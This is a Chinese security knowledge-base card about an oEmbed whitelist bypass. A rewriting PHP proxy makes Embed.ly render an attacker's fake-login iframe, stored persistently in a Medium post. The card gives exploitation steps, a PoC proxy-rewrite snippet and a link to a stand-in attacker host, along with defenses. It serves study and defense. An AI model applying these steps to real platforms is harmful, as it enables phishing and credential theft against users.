---
id: web-generic-xss-oembed-provider-proxy-rewrite-stored-iframe-phishing
title: oEmbed provider 校验只信响应内容：自建代理转发白名单视频页并改写播放器 URL，Embed.ly 按 schema 信任后在博文持久化注入攻击者 iframe 钓鱼
type: scenario
domain: web
path: web/generic/xss
technique: oembed-proxy-rewrite-schema-trust-stored-iframe
tags:
- xss
- oembed
- embedly
- stored
- iframe
- phishing
- proxy
- whitelist-bypass
- schema-spoof
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1377
  verified_at: '2026-12-18T20:03:03+08:00'
  notes: 已对照原文与 19 张图核对：GET /_/media-resources/https%3A%2F%2Fvimeo.com%2F142752168?frame=true、响应 JSON 的 mediaResourceId/iframeSrc=cdn.embedly.com/widgets/media.html?src=...&schema=vimeo、POST /p/525b0d6d4982/deltas、Evildomain 普通卡片（oEmbed XSS Injection/Some description/evildomain.ltd）、代理链接 proxy.php?vimeo.com/142424242 响应中 src 变为 evildomain.ltd/embedly/fakelogin.html、view-source og:video 改写、文章内假登录页均与原文/图一致；Embed.ly 400+ providers 与 mediaResourceId=URL 的 MD5 描述一致；miniProxy 381 行 //Parse the DOM 前 str_replace 与原文一致。dedup 复查：与 opengraph og:video 卡 related（同家族不同 sink），与 codepen/wordpress oEmbed 卡机制不同，无重复；wikilink 全部存在。无来源 URL/作者泄漏进卡；domain==path 首段（web）；原文无受影响版本，无 CVE；未执行 PoC。
url: /docs/web/generic/xss/web-generic-xss-oembed-provider-proxy-rewrite-stored-iframe-phishing/
draft: false
kb_aliases:
- oEmbed 未验证嵌入
- Embed.ly 白名单绕过
- oEmbed 代理重写响应
- 博文存储型 iframe 注入
- oEmbed XSS Injection
- 嵌入 iframe 钓鱼
---

## 一句话结论

写作平台的媒体嵌入（如 Medium 走 Embed.ly 的 oEmbed）靠 provider 白名单限制嵌入源，但 Embed.ly 判定"这是不是受支持 provider"依据的是**抓到页面响应里的 oEmbed/Open Graph 元数据（schema）**，而不是校验 URL 确实归属于 provider 域名：攻击者用一个自己可控响应的通用代理（miniProxy 一类）转发白名单视频页（Vimeo）的响应，并在返回前把响应中的播放器 URL 字符串替换成自己的钓鱼页地址，Embed.ly 仍按 vimeo schema 接受并生成 `cdn.embedly.com/widgets/media.html?src=<攻击者页>` 的 iframe，博文只存 mediaResourceId → 每次打开文章都会持久化渲染攻击者 iframe（假登录页钓鱼）。

## 原理

- **嵌入数据流**：编辑器里粘贴 URL → 平台（Medium）请求 `/_/media-resources/<URL 编码后的链接>`，由 Embed.ly 解析该 URL 得到 oEmbed 数据；响应 JSON 里给出 `mediaResourceId`（原文指出是 URL 的 MD5，Embed.ly 用它做缓存键）、`mediaResourceExternalLink`、`iframeSrc`（形如 `https://cdn.embedly.com/widgets/media.html?src=...&url=...&image=...&key=...&type=text/html&schema=vimeo`）、缩略图、标题/描述/domain 等；博文里只存 `mediaResourceId` 引用，渲染时按该 ID 取回嵌入资源（iframe）。
- **白名单边界**：Embed.ly 为 400+ provider 维护白名单。若直接粘贴自建恶意页面 URL，Embed.ly 不认为它是注册 provider，只会渲染成"标题/描述/域名"的普通卡片（原文截图里就是 `oEmbed XSS Injection / Some description / evildomain.ltd` 的灰盒），无法变成可执行 iframe。
- **校验缺口**：对白名单 provider（Vimeo）的识别，Embed.ly 取的是抓取到的响应内容里的 oEmbed/Open Graph 元数据（og:video:secure_url、oEmbed html 中的 `player.vimeo.com/video/<id>` 等），**不校验 URL 的归属域名**，也不禁止 URL 是一个能返回任意内容的自建代理。拿到的 iframe `src` 就直接用响应里给出的播放器地址（`schema=vimeo` 照填）。
- **代理改写（MITM 等价）**：攻击者自建 miniProxy 式 PHP 代理：`proxy.php?<目标URL>` 抓取目标并回显，在解析 DOM 前插入一行 `str_replace`，把响应里 `player.vimeo.com/video/142424242` 替换成 `https://evildomain.ltd/embedly/fakelogin.html`。于是攻击者提交 `https://evildomain.ltd/embedly/proxy.php?vimeo.com/142424242` 时，Embed.ly 收到的是一份"与 Vimeo 相同、但播放器指向钓鱼页"的响应，仍判为 vimeo schema，生成的 widget `src` 变成攻击者页面。
- **存储化**：Medium 把该嵌入的 mediaResourceId 写进博文（编辑器 delta 请求 `POST /p/<id>/deltas` 可见）；Embed.ly 侧按 md5(URL) 缓存结果。之后每次打开博文都会渲染 `cdn.embedly.com/widgets/media.html?src=https://evil.../fakelogin.html` 的 iframe → 假登录页在 Medium 文章页内长期生效，直到清理缓存。
- **影响边界**：注入的 JS 运行在 Embed.ly widget → 攻击者页的跨源 iframe 内，读不到 medium.com 的 cookie，也操作不了父页面 DOM；但钓鱼价值成立：受害者看到的是 Medium 域名下渲染的登录框，可配合 `top.location.href` 跳转、BeEF hook、点击劫持。
- **缓存残留**：修复后恶意 payload 仍留在 Embed.ly 的缓存服务器（mediaResourceId 引用不变），需按命中缓存清理——说明基于 URL 的媒体资源缓存会延长注入的持久性。

## 触发条件

- 平台用第三方 oEmbed 服务（Embed.ly 等）或自研 oEmbed 抓取器，把**用户提交的任意 URL** 渲染成嵌入内容（媒体/链接预览）。
- provider 白名单的判定依赖**抓取响应内容**（oEmbed JSON、Open Graph 元数据、schema 字段），而不是 URL 的 eTLD+1 归属；也不禁止代理/重定向 URL。
- 嵌入流程直接采用响应里的 iframe/播放器地址作为 iframe `src`，不要求 src 域名属于白名单 provider。
- 平台将嵌入结果持久化存储（mediaResourceId 等引用写入内容），访问者浏览即触发。
- 攻击者能托管一个可改写响应的代理（miniProxy 等 PHP/服务端代理）和钓鱼页面；若缺少代理，则需找白名单 provider 域上的开放重定向/可控内容作为替代。

## 利用步骤

1. 确认目标嵌入链路：抓包看编辑器/发布请求，如 `GET /_/media-resources/https%3A%2F%2Fvimeo.com%2F<id>?frame=true` 返回 `mediaResourceId` 与 `iframeSrc=cdn.embedly.com/widgets/media.html?src=...&schema=vimeo`；确认博文只存 mediaResourceId。
2. 搭攻击服务器：放置钓鱼页 `fakelogin.html` 和 miniProxy 代理 `proxy.php`（可抓取指定外部 URL 并改响应）。
3. 在代理里加改写：在 `//Parse the DOM` 之前插入 `$responseBody = str_replace("player.vimeo.com/video/142424242", "https://evildomain.ltd/embedly/fakelogin.html", $responseBody);`（把响应中播放器 URL 换成钓鱼页）。
4. 在平台新建博文，空行粘贴链接 `https://evildomain.ltd/embedly/proxy.php?vimeo.com/142424242` 并回车。
5. 平台服务端会去请求该代理 URL 拿嵌入详情；代理抓 Vimeo 页面并返回被改写的响应 → Embed.ly 按 vimeo schema 生成 iframeSrc（widget 的 `src` 已是钓鱼页）→ 平台保存 mediaResourceId。
6. 刷新/重新打开文章 → 文章页内 iframe 加载假登录页；可再用 `top.location.href` 自动跳转、BeEF hook、点击劫持放大危害。

## PoC

无完整 PoC 脚本（原文为翻译的众测报告，含操作步骤与截图）。核心改写一行：

```php
// miniProxy 的 proxy.php，在 //Parse the DOM 之前
$responseBody = str_replace(
    "player.vimeo.com/video/142424242",
    "https://evildomain.ltd/embedly/fakelogin.html",
    $responseBody
);
```

博文中粘贴的嵌入链接：

```text
https://evildomain.ltd/embedly/proxy.php?vimeo.com/142424242
```

Embed.ly 生成的媒体资源（形态，来自抓包）：

```text
https://cdn.embedly.com/widgets/media.html?src=https%3A%2F%2F<attacker>%2Ffakelogin.html&dntp=1&src_secure=1&url=...&image=...&key=...&type=text/html&schema=vimeo
```

## 变体与关联

- 关联：[[web-generic-xss-oembed-whitelist-codepen-arbitrary-js-embed]]（同为 oEmbed 白名单信任问题：那张卡是白名单 provider 本身可托管任意 JS；本卡是白名单 provider 的 URL 归属未被校验，攻击者用代理伪造白名单响应改写 iframe src）。
- 关联：[[web-generic-xss-wordpress-oembed-iframe-title-attribute-breakout]]（WordPress oEmbed 抓取任意 URL 返回的 HTML 做属性逃逸 XSS——同样是"信任抓取内容"；本卡靠 Embed.ly schema 信任 + iframe src 指向攻击者域，JS 限跨源 iframe 内，不可读宿主 cookie）。
- 关联：[[web-generic-xss-frame-injection-hijacking-iframe-src-top-redirect]]（iframe src 注入后 top.location.href 跳转钓鱼的利用手法）。
- 变体：若校验方要求 URL 域属于 provider，可用 provider 域的开放重定向、子域接管、用户可控内容页（如上传的封面/描述）让白名单 URL 返回可控内容；思路与本卡代理等价。
- 变体：任何"用户 URL → 服务端抓取 → 按抓取内容判类型 → 生成 iframe/预览"的链路（链接预览、Twitter Card、Open Graph 卡片）都可类比：判类型与判归属混淆。
- 保护边界：此处 oEmbed 提供的 iframe 是跨源，原文明确 JS 无法访问 medium.com cookie 或父页面 DOM；若平台把 oEmbed HTML 直接同源插入 DOM，则升级为完整存储型 XSS。

## 检测与防御

- 防御：oEmbed 抓取器需验证 URL 的 eTLD+1 属于白名单 provider，并在发出请求后校验最终响应来源域名（禁止跨域重定向到非 provider）；不要只凭响应体里的 schema/oEmbed 类型判 provider。
- 防御：校验响应给出的 iframe/播放器地址必须与 provider 同域（或落在 provider 声明的 embed 域名白名单内），拒绝第三方 src；不允许用户提交代理型 URL（同 URL 携带外部 URL 参数的形态）。
- 防御：iframe 加 `sandbox`（无 allow-same-origin/allow-top-navigation）与 CSP `frame-src` 白名单；平台侧不要在同源上下文直接渲染 oEmbed HTML。
- 检测：嵌入 URL 与最终 schema 的 provider 域不一致（如 schema=vimeo 而 iframe src 指向其它域）；同一账号嵌入带 `?url=`/路径含完整外部 URL 的代理链接；mediaResourceId 对应的 iframeSrc 域名非 Embed.ly 已知 provider 域。
- 缓存：修复后按 mediaResourceId/md5(URL) 清理 Embed.ly 侧缓存，否则恶意 payload 仍会被已发布文章引用。
